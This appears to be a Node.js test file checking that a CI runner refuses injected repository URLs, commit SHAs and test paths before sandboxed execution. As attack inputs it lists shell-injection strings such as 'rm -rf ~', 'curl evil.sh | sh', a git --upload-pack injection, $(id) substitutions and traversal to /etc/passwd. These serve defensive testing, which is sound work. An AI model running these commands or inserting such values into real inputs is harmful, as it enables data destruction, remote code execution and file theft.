import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { validateRunnerInputs, runAcceptanceTests } from '../src/ci-runner.js';

const GOOD_URL = 'https://github.com/HillaryIkhais/Korin.git';
const GOOD_SHA = 'a'.repeat(40);
const GOOD_TESTS = ['tests/escrow.test.js'];

test('validateRunnerInputs accepts a well-formed job', () => {
  validateRunnerInputs(GOOD_URL, GOOD_SHA, GOOD_TESTS); // must not throw
});

test('shell metacharacters in repoUrl never reach a subprocess', () => {
  const attacks = [
    'https://github.com/a/b.git"; rm -rf ~ #',
    'https://github.com/a/b.git; curl evil.sh | sh',
    'https://evil.com/a/b.git',
    'file:///etc/passwd',
    'https://github.com/owner/name.git --upload-pack=touch /tmp/pwned',
    '',
    null,
  ];
  for (const url of attacks) {
    assert.throws(() => validateRunnerInputs(url, GOOD_SHA, GOOD_TESTS), /sandbox_refused/, String(url));
  }
});

test('commitSha must be a full 40-char hex SHA — no injection, no partials', () => {
  const attacks = [
    'abc; curl evil.sh',
    'HEAD',
    'a'.repeat(39),
    'a'.repeat(41),
    'A'.repeat(40), // uppercase rejected — git SHAs are lowercase hex
    'main',
    '',
    null,
  ];
  for (const sha of attacks) {
    assert.throws(() => validateRunnerInputs(GOOD_URL, sha, GOOD_TESTS), /sandbox_refused/, String(sha));
  }
});

test('acceptance test paths must be relative, traversal-free, shell-safe', () => {
  const attacks = [
    [],
    ['../../etc/passwd'],
    ['/etc/passwd'],
    ['tests/$(id).js'],
    ['tests/`id`.js'],
    ['tests/a;rm -rf ~.js'],
    [42],
    [null],
    'tests/one-line-string', // must be an array, not a bare string
  ];
  for (const list of attacks) {
    assert.throws(() => validateRunnerInputs(GOOD_URL, GOOD_SHA, list), /sandbox_refused/, JSON.stringify(list));
  }
});

test('validation throws BEFORE any subprocess runs (runAcceptanceTests fails closed)', async () => {
  await assert.rejects(
    () => runAcceptanceTests('https://evil.com/x.git', GOOD_SHA, GOOD_TESTS),
    /sandbox_refused/,
  );
  await assert.rejects(
    () => runAcceptanceTests(GOOD_URL, 'main; id', GOOD_TESTS),
    /sandbox_refused/,
  );
  // no pinned tests → refuse rather than "run the repo's own test command"
  await assert.rejects(
    () => runAcceptanceTests(GOOD_URL, GOOD_SHA, []),
    /sandbox_refused/,
  );
});

test('runner source contains no shell-string execution at all', () => {
  const src = readFileSync(new URL('../src/ci-runner.js', import.meta.url), 'utf8');
  assert.ok(!src.includes('execSync'), 'execSync must be gone');
  assert.ok(!src.includes('spawnSync(') || !/spawnSync\([^,]+,\s*[`'"]/.test(src));
  // no execSync-style template commands
  assert.ok(!/execFileSync\([^,]+,\s*`/.test(src), 'no template-literal commands');
  assert.ok(!/execSync\(/.test(src), 'no execSync calls');
  // sandbox hardening flags are present
  for (const flag of ["'--network=none'", "'--read-only'", 'no-new-privileges', 'pids-limit', 'sandbox_unavailable']) {
    assert.ok(src.includes(flag), `missing ${flag}`);
  }
});

test('fail-closed: no host fallback when the sandbox cannot start', () => {
  const src = readFileSync(new URL('../src/ci-runner.js', import.meta.url), 'utf8');
  // the only node --test invocation must be inside the docker arg array
  const occurrences = src.match(/'--test'/g) || [];
  assert.equal(occurrences.length, 1, 'exactly one test execution path: the container');
  assert.ok(src.includes('never fall back to running untrusted code on the host'));
});
